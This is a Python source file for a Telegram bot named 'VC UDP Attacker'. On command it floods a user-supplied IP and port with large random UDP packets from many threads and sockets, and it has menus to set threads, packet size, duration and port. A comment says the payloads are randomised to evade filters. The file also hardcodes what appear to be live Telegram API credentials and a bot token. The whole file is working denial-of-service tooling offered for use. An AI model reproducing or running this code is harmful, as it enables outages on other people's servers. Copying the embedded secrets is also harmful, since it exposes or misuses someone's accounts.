import asyncio
import socket
import os
import json
import threading
import random
import time
from pyrogram import Client, filters
from pyrogram.types import (
    Message, InlineKeyboardMarkup,
    InlineKeyboardButton, CallbackQuery
)

API_ID    = 13462172
API_HASH  = "61e3e4a3c4d1a6dd220d8771487ba691"
BOT_TOKEN = "8800826100:AAEoY-x3AOjul5IJIrYLzRYcJokm3xQCZwI"

SETTINGS_FILE = "settings.json"

def load_json(path: str) -> dict:
    if os.path.exists(path):
        with open(path) as f:
            return json.load(f)
    return {}

def save_json(path: str, data: dict):
    with open(path, "w") as f:
        json.dump(data, f, indent=2)

settings: dict = load_json(SETTINGS_FILE)

def default_settings() -> dict:
    return {
        "threads":     100,
        "packet_size": 65507,
        "duration":    120,
        "port":        1935
    }

def get_settings(uid: str) -> dict:
    if uid not in settings:
        settings[uid] = default_settings()
        save_json(SETTINGS_FILE, settings)
    return settings[uid]

attack_registry: dict[str, threading.Event] = {}

bot = Client(
    "vc_attack_bot",
    api_id=API_ID,
    api_hash=API_HASH,
    bot_token=BOT_TOKEN
)

def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("Attack",    callback_data="menu_attack"),
            InlineKeyboardButton("Settings",  callback_data="menu_settings"),
        ],
        [
            InlineKeyboardButton("Stop Attack", callback_data="menu_stop"),
            InlineKeyboardButton("Status",      callback_data="menu_status"),
        ]
    ])

def settings_menu_kb(uid: str) -> InlineKeyboardMarkup:
    s = get_settings(uid)
    return InlineKeyboardMarkup([
        [InlineKeyboardButton(f"Threads: {s['threads']}",      callback_data="edit_threads")],
        [InlineKeyboardButton(f"Packet: {s['packet_size']} B", callback_data="edit_packet")],
        [InlineKeyboardButton(f"Duration: {s['duration']}s",   callback_data="edit_duration")],
        [InlineKeyboardButton(f"Port: {s['port']}",            callback_data="edit_port")],
        [
            InlineKeyboardButton("Reset Defaults", callback_data="edit_reset"),
            InlineKeyboardButton("Back",           callback_data="menu_back"),
        ]
    ])

MENU_TEXT = "VC UDP Attacker\n\npick an option below"

@bot.on_message(filters.command("start") & filters.private)
async def start(client: Client, message: Message):
    await message.reply(MENU_TEXT, reply_markup=main_menu_kb())

@bot.on_callback_query()
async def cb_router(client: Client, cb: CallbackQuery):
    uid  = str(cb.from_user.id)
    data = cb.data

    if data == "menu_back":
        await cb.message.edit_text(MENU_TEXT, parse_mode=None, reply_markup=main_menu_kb())

    elif data == "menu_attack":
        await cb.message.edit_text(
            "send: /attack <ip>\n\nexample: /attack 91.108.17.18",
            parse_mode=None,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Back", callback_data="menu_back")]
            ])
        )

    elif data == "menu_settings":
        await cb.message.edit_text(
            "Settings - tap a field to edit it.",
            parse_mode=None,
            reply_markup=settings_menu_kb(uid)
        )

    elif data == "menu_stop":
        if uid in attack_registry:
            attack_registry[uid].set()
            del attack_registry[uid]
            await cb.answer("attack stopped.", show_alert=True)
        else:
            await cb.answer("no active attack.", show_alert=True)

    elif data == "menu_status":
        s      = get_settings(uid)
        active = uid in attack_registry
        text   = (
            f"Status\n\n"
            f"attack:  {'running' if active else 'idle'}\n\n"
            f"threads:  {s['threads']}\n"
            f"packet:   {s['packet_size']} B\n"
            f"duration: {s['duration']} s\n"
            f"port:     {s['port']}"
        )
        await cb.message.edit_text(
            text,
            parse_mode=None,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Back", callback_data="menu_back")]
            ])
        )

    elif data.startswith("edit_"):
        field = data[5:]

        if field == "reset":
            settings[uid] = default_settings()
            save_json(SETTINGS_FILE, settings)
            await cb.answer("reset to defaults.", show_alert=True)
            await cb.message.edit_text(
                "Settings - tap a field to edit it.",
                parse_mode=None,
                reply_markup=settings_menu_kb(uid)
            )
            return

        field_map = {
            "threads":  ("threads",     int, "number of threads e.g. 100"),
            "packet":   ("packet_size", int, "packet size in bytes max 65507"),
            "duration": ("duration",    int, "attack duration in seconds e.g. 120"),
            "port":     ("port",        int, "target port e.g. 1935"),
        }

        if field not in field_map:
            await cb.answer()
            return

        key, cast, hint = field_map[field]

        await cb.message.edit_text(
            f"send new value for {key}\n{hint}",
            parse_mode=None,
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("Back", callback_data="menu_settings")]
            ])
        )

        @bot.on_message(filters.private & filters.user(cb.from_user.id), group=1)
        async def catch_value(c: Client, m: Message):
            try:
                val = cast(m.text.strip())
                settings[uid][key] = val
                save_json(SETTINGS_FILE, settings)
                await m.reply(
                    f"{key} set to {val}",
                    parse_mode=None,
                    reply_markup=settings_menu_kb(uid)
                )
            except Exception:
                await m.reply("invalid value. send a number.", parse_mode=None)
            try:
                c.remove_handler(*catch_value.handler)
            except Exception:
                pass

        await cb.answer()

    else:
        await cb.answer()

@bot.on_message(filters.command("attack"))
async def attack_cmd(client: Client, message: Message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        await message.reply("/attack <ip>", parse_mode=None)
        return
    uid = str(message.from_user.id)
    ip  = parts[1].strip()
    await _launch_attack(message, uid, ip)

async def _launch_attack(message: Message, uid: str, ip: str):
    s = get_settings(uid)

    if uid in attack_registry:
        attack_registry[uid].set()
        del attack_registry[uid]
        await asyncio.sleep(0.5)

    stop_event = threading.Event()
    attack_registry[uid] = stop_event

    def flood_worker(target_ip: str, port: int, psize: int, dur: int, ev: threading.Event):
        # multiple sockets per thread = more throughput
        socks = [socket.socket(socket.AF_INET, socket.SOCK_DGRAM) for _ in range(3)]
        payload = random.randbytes(psize)
        end     = time.time() + dur
        while not ev.is_set() and time.time() < end:
            for sock in socks:
                try:
                    # randomize payload each burst to bypass filters
                    sock.sendto(random.randbytes(psize), (target_ip, port))
                except Exception:
                    pass
        for sock in socks:
            try:
                sock.close()
            except Exception:
                pass

    def launch_threads():
        workers = []
        for _ in range(s["threads"]):
            t = threading.Thread(
                target=flood_worker,
                args=(ip, s["port"], s["packet_size"], s["duration"], stop_event),
                daemon=True
            )
            t.start()
            workers.append(t)
        for w in workers:
            w.join()
        if uid in attack_registry:
            del attack_registry[uid]

    threading.Thread(target=launch_threads, daemon=True).start()

    msg = await message.reply(
        f"Attack launched\n\ntarget: {ip}:{s['port']}\nthreads: {s['threads']}\npacket: {s['packet_size']} B\nduration: {s['duration']} s\n\nstatus: flooding...",
        parse_mode=None,
        reply_markup=InlineKeyboardMarkup([
            [InlineKeyboardButton("Stop", callback_data="menu_stop")],
            [InlineKeyboardButton("Menu", callback_data="menu_back")]
        ])
    )

    async def update_status():
        dur     = s["duration"]
        elapsed = 0
        while elapsed < dur:
            await asyncio.sleep(10)
            elapsed += 10
            if uid not in attack_registry:
                break
            remaining = max(dur - elapsed, 0)
            try:
                await msg.edit(
                    f"Attack running\n\ntarget: {ip}:{s['port']}\nthreads: {s['threads']}\npacket: {s['packet_size']} B\n\ntime left: {remaining}s",
                    parse_mode=None,
                    reply_markup=InlineKeyboardMarkup([
                        [InlineKeyboardButton("Stop", callback_data="menu_stop")],
                        [InlineKeyboardButton("Menu", callback_data="menu_back")]
                    ])
                )
            except Exception:
                pass
        try:
            await msg.edit(
                f"Attack finished\n\ntarget: {ip}:{s['port']}\nduration: {s['duration']}s completed.",
                parse_mode=None,
                reply_markup=main_menu_kb()
            )
        except Exception:
            pass

    asyncio.create_task(update_status())

@bot.on_message(filters.command("stop"))
async def stop_cmd(client: Client, message: Message):
    uid = str(message.from_user.id)
    if uid in attack_registry:
        attack_registry[uid].set()
        del attack_registry[uid]
        await message.reply("attack stopped.", parse_mode=None, reply_markup=main_menu_kb())
    else:
        await message.reply("no active attack.", parse_mode=None, reply_markup=main_menu_kb())

if __name__ == "__main__":
    print("[*] bot live. 6767")
    bot.run()
